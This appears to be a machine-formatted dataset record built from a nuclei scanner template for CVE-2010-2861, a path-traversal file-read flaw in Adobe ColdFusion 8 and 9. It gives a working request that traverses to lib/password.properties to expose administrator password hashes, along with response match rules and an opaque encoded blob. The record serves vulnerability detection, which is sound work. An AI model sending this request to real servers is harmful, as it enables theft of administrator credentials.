# Slot: 0223f9ecefae5f2e
## Domain
security/nuclei/high

## Invariant
Adobe ColdFusion 8.0/8.0.1/9.0/9.0.1 LFI

## Context
tags: cve, cve2010, adobe, kev, vulhub, coldfusion, lfi, vkev, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2010/CVE-2010-2861.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/CFIDE/administrator/enter.cfm?locale=../../../../../../../lib/password.properties%00en']

## Gate
- word part=body values=['rdspassword=', 'encrypted='] cond=and
- status part=body values=[200] cond=or

## Embedding
6dzwAhr5/wruBA7/C//8DP0L7/8Y+Bz67wcA5gXPA/4EAQoL+/ToAwsE7PUE+wEAB/kN8QAS+/QS+PwK/wm+FwID+uXr+/YDAQYbDBD+A/T6BvoD+xH8/xL8+PITAOcHF/8Cf+/+8/0b+v/2AfMD/A3oAAcBA/sTEggJ9wwFCSEAFgIUBfn7CP8KG/f+GOgG9xHrDvLsCBbuDAb8DAcFEAbl7yHr6AUS+wD9/QL3Bgf8EgAL7Pr7FA729/4EDdvuAxAMCfgECuwYCgj94Qf47hH/9xUN+e4P6Q8JAAEE8ZoI7O/28AAF9xAPEPPsB/YY7e0Q/vT4/wcPJvEM9AQXEOIR9P8MAg719//rEu78Cvz7AAQCCgX98wEH9g/z+uoR/xP5KPH9DwIDDhMAAgH9CPgCAf8OAQAR7f7q++4OCLILFgX1/P7l8ADvBPn8AA4M8RH47/kzBOsA8/8MAfsIDwL++vUD9P8JFP/77/EX/Pf1DAD6CxABCfD29hP5ERf1

## Metadata
- source: marked
- severity: high
